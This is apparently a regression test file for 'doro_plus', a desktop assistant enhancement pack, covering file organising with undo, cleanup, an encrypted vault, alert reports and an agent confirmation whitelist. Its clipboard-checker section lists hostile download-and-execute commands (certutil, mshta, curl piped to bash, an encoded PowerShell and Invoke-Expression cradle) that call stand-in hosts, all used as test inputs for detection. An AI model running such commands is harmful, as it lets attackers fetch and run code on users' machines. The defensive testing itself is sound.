# -*- coding: utf-8 -*-
"""增强包 doro_plus 回归：隔离配置目录，绝不碰用户真实数据。"""
import json
import os
import sys
import tempfile
import time

WORK = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(WORK, 'doro_pet'))
CFG_DIR = tempfile.mkdtemp(prefix='doropet_plus_test_')
os.environ['DOROPET_CONFIG_DIR'] = CFG_DIR
SANDBOX = tempfile.mkdtemp(prefix='doropet_plus_files_')

import doro_plus as dp
import file_assistant as fa
import update_client as upd

PASS, FAIL = [], []


def check(name, cond):
    (PASS if cond else FAIL).append(name)
    print(('  PASS  ' if cond else '  FAIL  ') + name)


def mk(name, data=b'hello doro'):
    p = os.path.join(SANDBOX, name)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, 'wb') as fp:
        fp.write(data)
    return p


# --- 版本 ---
check('版本已升 2.9.9/299', upd.CURRENT_VERSION == '2.9.9' and upd.CURRENT_CODE == 299)
check('状态目录隔离', dp._path('x').startswith(CFG_DIR))

# --- 1 行为信号分档 ---
a = mk('old_installer.exe', b'MZ' + b'x' * 4096)
b = mk('keep.pdf', b'%PDF' + b'x' * 2048)
fa.set_tags(a, ['重要'])
scan = {'categories': [{'id': 'installers', 'title': '下载目录里的安装包',
                        'level': 'review', 'items': [
                            {'path': a, 'size': os.path.getsize(a), 'mtime': 0, 'reason': '大'},
                            {'path': b, 'size': os.path.getsize(b), 'mtime': 0, 'reason': '小'}]}]}
adv = dp.advise_cleanup(scan)
levels = {x['level']: x['items'] for x in adv['buckets']}
check('三档齐全', set(levels) == {'safe', 'review', 'careful'})
check('标「重要」的进「删之前想一想」',
      any(os.path.basename(i['path']) == 'old_installer.exe' for i in levels['careful']))
check('每条都有理由', all(i['reasons'] for v in levels.values() for i in v))
check('信号带 tag_important', dp.behavior_signals(a, recent=set())['tag_important'])
check('损坏条目被跳过', dp.advise_cleanup(
    {'categories': [{'id': 'x', 'title': 'x', 'level': 'safe',
                     'items': [{'path': os.path.join(SANDBOX, 'nope'), 'size': 1, 'mtime': 0}]}]}
)['total'] == 0)
check('lnk 二进制提路径', any('C:\\' in p for p in dp._lnk_paths(
    (r'C:\Users\test\file.txt').encode('utf-16-le'))))

# --- 2/3 整理与撤销 ---
root = os.path.join(SANDBOX, 'Downloads')
os.makedirs(root, exist_ok=True)
for n, d in [('setup.exe', b'MZ'), ('a.zip', b'PK'), ('note.pdf', b'%PDF'),
             ('pic.png', b'\x89PNG'), ('song.mp3', b'ID3'), ('x.py', b'print(1)')]:
    with open(os.path.join(root, n), 'wb') as fp:
        fp.write(d)
plan = dp.organize_plan(root, os.path.join(root, 'Doro整理'))
check('整理计划只出清单', plan['total'] > 0 and not plan['error'])
check('六类分堆', {g['category'] for g in plan['groups']} ==
      {'安装包', '压缩包', '文档', '图片', '音视频', '代码与脚本'})
check('预览未动文件', all(os.path.exists(m['src']) and not os.path.exists(m['dst'])
                     for m in plan['moves']))
check('同名不覆盖', len({os.path.normcase(m['dst']) for m in plan['moves']}) == len(plan['moves']))
r = dp.organize_apply(plan)
check('整理执行成功', r['moved'] == len(plan['moves']) and not r['fail'])
check('文件真的移走了', all(os.path.exists(m['dst']) and not os.path.exists(m['src'])
                      for m in plan['moves']))
ok, res = dp.undo_last('organize')
check('整理可撤销', ok and res['count'] == len(plan['moves']))
check('撤销后回原位', all(os.path.exists(m['src']) for m in plan['moves']))
ok2, _ = dp.undo_last('organize')
check('撤销点用完不重复', not ok2)

# --- 3 清理与后悔药 ---
c = mk('to_clean.tmp', b'x' * 1000)
cr = dp.cleanup_move([c])
check('清理不彻底删除', cr['ok'] == 1 and not os.path.exists(c))
inside = dp.cleanup_trash_dir(cr['undo_id'])
check('清理进 Doro 暂存区', os.path.isdir(inside) and len(os.listdir(inside)) == 1)
check('清理历史有记录', dp.cleanup_history() and dp.cleanup_history()[-1]['count'] == 1)
ok3, res3 = dp.undo_last('cleanup')
check('上次清理可还原', ok3 and os.path.exists(c) and res3['count'] == 1)
check('受保护路径被拒', dp.cleanup_move(['C:\\Windows\\system32\\drivers\\etc\\hosts'])['ok'] == 0)

# --- 4/5 批量体检与说人话 ---
infos = [
    {'name': 'a.exe', 'path': 'x', 'verdict': 'danger', 'verdict_text': '高风险，建议不要运行',
     'size': 100, 'size_human': '100 B', 'findings': [{'level': 'high', 'title': '伪装扩展名'}],
     'explain': ['PE 可执行文件']},
    {'name': 'b.pdf', 'path': 'y', 'verdict': 'clean', 'size': 10, 'size_human': '10 B',
     'findings': [], 'explain': []},
    {'name': 'c.js', 'path': 'z', 'verdict': 'suspicious', 'size': 20, 'size_human': '20 B',
     'findings': [{'level': 'medium', 'title': '混淆'}], 'explain': []},
]
s = dp.batch_summary(infos)
check('汇总计数正确', s['total'] == 3 and s['counts'] == {'clean': 1, 'suspicious': 1,
                                                     'danger': 1, 'unknown': 0})
check('高危排最前', s['rows'][0]['name'] == 'a.exe')
check('汇总一句话', '1 高危' in s['headline'])
w, src = dp.plain_words(infos[0])
check('本地模板说人话', src == 'local' and '别双击' in w)
w2, src2 = dp.plain_words(infos[0], lambda p: '模型版：这东西别点。')
check('模型润色可用', src2 == 'llm' and w2.startswith('模型版'))
w3, src3 = dp.plain_words(infos[0], lambda p: (_ for _ in ()).throw(RuntimeError()))
check('模型挂了降级', src3 == 'local')
check('追问该删吗', '回收站' in dp.answer_about(infos[0], '我该删吗'))
check('追问干什么的', 'PE' in dp.answer_about(infos[0], '它是干什么的'))

# --- 6 磁盘预警 ---
d = dp.disk_status()
check('磁盘状态结构', d['ok'] and 'free_gb' in d and d['level'] in ('ok', 'warn', 'danger'))
check('阈值触发预警', dp.disk_status(cleanable=0, threshold_gb=10**6)['level'] != 'ok')

# --- 7 保险箱（DPAPI 真 roundtrip） ---
v = mk('vault_me.txt', '苏星宇的重要文件'.encode('utf-8'))
okv, rv = dp.vault_add(v)
check('加密备份成功', okv and isinstance(rv, dict))
if okv:
    check('保险箱有密文文件', os.path.isfile(os.path.join(CFG_DIR, 'vault', rv['id'] + '.bin')))
    with open(os.path.join(CFG_DIR, 'vault', rv['id'] + '.bin'), 'rb') as fp:
        blob = fp.read()
    check('盘上不是明文', '苏星宇'.encode('utf-8') not in blob)
    os.remove(v)
    okr, out = dp.vault_restore(rv['id'])
    check('还原出原文', okr and open(out, 'rb').read() == '苏星宇的重要文件'.encode('utf-8'))
check('超大文件拒收', not dp.vault_add(mk('big.bin', b'x' * (6 * 1024 * 1024)))[0])
check('不存在的文件拒收', not dp.vault_add(os.path.join(SANDBOX, 'none'))[0])

# --- 8 下载即体检 ---
wd = os.path.join(SANDBOX, 'Watch')
os.makedirs(wd, exist_ok=True)
r0 = dp.poll_downloads(wd)
check('首次快照无新文件', r0['new'] == [])
with open(os.path.join(wd, 'new.exe'), 'wb') as fp:
    fp.write(b'MZ')
r1 = dp.poll_downloads(wd)
check('新文件被检出', r1['new'] == ['new.exe'])
check('第二次不重复报', dp.poll_downloads(wd)['new'] == [])

# --- 9 剪贴板危险命令 ---
cases = [
    ('powershell -enc SQBlAHgA', True, 'high'),
    ('certutil -urlcache -f http://evil/x.exe y.exe', True, 'high'),
    ('mshta http://evil/a.hta', True, 'high'),
    ('curl http://x/a.sh | bash', True, 'high'),
    ('Invoke-Expression (New-Object Net.WebClient).DownloadString("http://x")', True, 'medium'),
    ('api_key = abcdefghijklmnopqrstuvwxyz', True, 'medium'),
    ('今天天气不错，写点作业', False, 'ok'),
]
for text, hit, level in cases:
    rr = dp.clipboard_check(text)
    check('剪贴板 %s → %s' % (text[:24], level), rr['hit'] == hit and rr['level'] == level)
check('剪贴板带指纹', dp.clipboard_check(cases[0][0])['fingerprint'])
check('剪贴板超长不炸', dp.clipboard_check('powershell -enc ' + 'A' * 300000)['hit'])

# --- 10 降噪周报 ---
now = time.time()
for i in range(5):
    dp.note_alert({'rule': 'cpu_high', 'subject': '整机', 'level': 'warn',
                   'ts': now - i * 30, 'time': time.strftime('%Y-%m-%d %H:%M:%S',
                                                             time.localtime(now - i * 30))})
dp.note_alert({'rule': 'site_risk', 'subject': 'https://evil.example.com/a',
               'level': 'high', 'ts': now - 100, 'time': '2026-12-18 10:00:00',
               'site': 'evil.example.com'})
rows = [a for a in dp._load(dp.ALERT_FILE, [])]
folded = dp.fold_alerts(rows)
check('同类告警折叠', len(folded) < len(rows))
check('折叠带次数', any(g.get('count', 0) > 1 for g in folded))
wk = dp.weekly_report(now=now)
check('周报有总数', wk['total'] >= 6 and wk['folded'] > 0)
check('周报站点榜', wk['sites'] and wk['headline'])
check('周报按天', wk['by_day'])

# --- 11 启动项体检（mock PowerShell，不真跑系统查询） ---
orig_ps = fa._run_powershell
fa._run_powershell = lambda s, timeout=25: (
    json.dumps([{'Name': 'Good', 'Command': 'C:\\App\\app.exe', 'Location': 'HKCU'}])
    if 'StartupCommand' in s else
    json.dumps([{'TaskName': 'T1', 'TaskPath': '\\', 'State': 'Ready'}]))
try:
    au = dp.startup_audit()
finally:
    fa._run_powershell = orig_ps
check('启动项体检结构', set(('startup', 'tasks', 'services', 'suspect', 'summary')) <= set(au))
check('体检能出结论', '自启 1 项' in au['summary'] and len(au['tasks']) == 1)
check('无异常不误报', au['suspect'] == [])

# --- 12 长期记忆 ---
check('记住事实', dp.remember('报销单在哪', '在下载目录')[0])
check('记住偏好', dp.remember('浏览器', '不装 Chrome', 'preference')[0])
check('重复 key 覆盖', len(dp.recall('报销单')) == 1)
check('按类过滤', len(dp.recall(kind='preference')) == 1)
check('上下文可拼', '不装 Chrome' in dp.memory_context())
check('拒绝记密钥', not dp.remember('api_key', 'sk-xxxx')[0])
check('忘掉', dp.forget('浏览器') == 1 and not dp.recall('浏览器'))

# --- 13 主动提醒 ---
tips = dp.proactive_tips({'idle_minutes': 120, 'installers': 8, 'important': 3, 'vaulted': 1})
check('主动提醒覆盖三类', {t['tag'] for t in tips} == {'sedentary', 'installers', 'backup'})
check('提醒有冷却', dp.proactive_tips({'idle_minutes': 120, 'installers': 8,
                                   'important': 3, 'vaulted': 1}) == [])
check('没触发不提醒', dp.proactive_tips({'idle_minutes': 5, 'installers': 0,
                                    'important': 0, 'vaulted': 0}) == [])

# --- 15 离线 TTS（不强制成功，只验证不抛异常且返回二元组） ---
oktts, ttsres = dp.offline_tts('测试离线语音')
check('离线 TTS 返回可判定结果', isinstance(oktts, bool) and isinstance(ttsres, str))
if oktts:
    check('离线 TTS 生成 wav', os.path.isfile(ttsres) and ttsres.endswith('.wav'))

# --- 18 定时任务 ---
oks, item = dp.schedule_add('daily_security', 9, 0, 'daily')
check('定时任务可添加', oks and len(dp.schedule_list()) == 1)
check('未知类型拒绝', not dp.schedule_add('evil', 9)[0])
check('到点判定', dp.schedule_due(time.struct_time((2026, 12, 18, 9, 0, 0, 4, 352, 0))) ==
      [item['id']])
check('不到点不触发', dp.schedule_due(time.struct_time((2026, 12, 18, 10, 0, 0, 4, 352, 0))) == [])
check('刚跑过不重复', dp.schedule_due(
    time.struct_time((2026, 12, 18, 9, 0, 0, 4, 352, 0)),
    last_run={item['id']: time.time()}) == [])
check('定时任务可删', dp.schedule_remove(item['id']) == 1)

# --- 19 插件更新检查 ---
local = {'plugins': [{'id': 'a', 'version': '1.0.0'}, {'id': 'b', 'version': '2.0.0'}]}
remote = {'plugins': [{'id': 'a', 'version': '1.1.0'}, {'id': 'b', 'version': '2.0.0'}]}
pv = dp.plugin_version_check(local, remote)
check('插件版本比较', pv['updates'] == ['a'] and '1 个插件有新版' in pv['headline'])

# --- 20 统计看板 ---
st = dp.stats_snapshot()
check('统计含关键指标', all(k in st for k in ('blocked', 'folded', 'cleaned_bytes_human',
                                          'cleaned_files', 'vault_files', 'memories',
                                          'schedules', 'weekly', 'series')))
check('统计数字对得上', st['blocked'] >= 6 and st['cleaned_files'] >= 1)

# --- 16/17 白名单扩容 + 多步回滚预览 ---
import task_agent as ta
ms = dp.multi_step_plan(root)
check('多步计划 6 步', len(ms['steps']) == 6 and
      [x['id'] for x in ms['steps']] == ['scan', 'classify', 'preview',
                                         'confirm', 'execute', 'undo'])
check('预览逐条给出去向', len(ms['steps'][2]['rows']) == len(ms['plan']['moves']))
check('多步计划只看不动', all(os.path.exists(m['src']) for m in ms['plan']['moves']))
check('自然语言 → 多步预览', ta.parse_local('帮我把下载目录整理一下')[0] == 'multi_step_preview')
check('确认整理 → 动作工具', ta.parse_local('确认整理')[0] == 'organize_downloads')
check('打开网页提取 URL', ta.parse_local('打开网页 https://example.com/a')[1]['url'] ==
      'https://example.com/a')
check('打开文件提取路径', 'C:' in ta.parse_local('打开文件 C:\\Users\\me\\a.pdf')[1]['path'])
tid, args = ta.parse_local('打开网页 https://example.com')
check('动作类强制二次确认',
      ta.execute({'tool': tid, 'args': args, 'confirmed': False},
                 {'cfg': {}, 'handlers': {}}).get('need_confirm') is True)
def _fake_handler(a, c):
    return {'ok': True, 'lines': ['已打开']}


check('动作确认后才执行',
      ta.execute({'tool': tid, 'args': args, 'confirmed': True},
                 {'cfg': {}, 'handlers': {tid: _fake_handler}})['ok'])
check('新工具都在白名单里', all(t in ta.TOOL_MAP for t in
      ('multi_step_preview', 'open_web', 'open_file', 'organize_downloads')))
src = open(os.path.join(WORK, 'doro_pet', 'doro_pet.py'), encoding='utf-8').read()
check('主程序已挂 4 个执行器',
      all(("'%s': h_" % t) in src for t in
          ('multi_step_preview', 'open_web', 'open_file', 'organize_downloads')))
check('越权规则仍生效', ta.detect_deny('删掉 C 盘的文件') is not None)

# --- 14 截图问 Doro ---
shot = mk('shot.png', b'\x89PNG\r\n' + b'x' * 64)
msgs = dp.vision_messages(shot, '这页是不是钓鱼页面？')
check('图文消息体可构造', len(msgs) == 1 and len(msgs[0]['content']) == 2)
check('图片走 data URL 不上传', msgs[0]['content'][1]['image_url']['url'].startswith('data:image/png;base64,'))
t1, s1 = dp.screenshot_answer(shot, '这是啥')
check('无视觉模型时本地兜底', s1 == 'local' and '截图已截好' in t1)
t2, s2 = dp.screenshot_answer(shot, '这是啥', lambda m: '这是伪装的登录页，别输密码。')
check('有视觉模型能回答', s2 == 'llm' and '别输密码' in t2)
check('截图坏路径不炸', dp.screenshot_answer(os.path.join(SANDBOX, 'none.png'), 'x')[1] == 'local')

# --- UI 冒烟 ---
try:
    os.environ.setdefault('QT_QPA_PLATFORM', 'offscreen')
    from PyQt5.QtWidgets import QApplication, QTabWidget
    app = QApplication.instance() or QApplication([])
    import doro_plus_ui as ui
    panel = ui.PlusPanel(None)
    check('面板 8 个页签', panel.tabs.count() == 8)
    check('截图页存在', hasattr(panel, 'shot_preview') and hasattr(panel, 'shot_out'))
    from PyQt5.QtCore import Qt as _Qt
    check('面板无置顶标志', not (panel.windowFlags() & _Qt.WindowStaysOnTopHint))
    panel._on_done(('plan', dp.organize_plan(root, os.path.join(root, 'Doro整理'))))
    check('面板能接整理预览', panel.org_table.rowCount() > 0)
    panel._on_done(('inspect', infos))
    check('面板能接体检汇总', panel.ins_table.rowCount() == 3)
    panel._on_done(('startup', dp.startup_audit()))
    check('面板能接启动项结果', '自启' in panel.sched_out.toPlainText())
    panel._stats_refresh()
    check('面板统计页可刷新', '数据看板' in panel.stats_text.toPlainText())
    panel.close()
except Exception as e:
    check('UI 冒烟无异常', False)
    print('  UI 异常：', e)

print('\n=== 汇总 %d PASS / %d FAIL ===' % (len(PASS), len(FAIL)))
if FAIL:
    print('失败项：' + '；'.join(FAIL))
    sys.exit(1)
print('增强包测试全部通过')
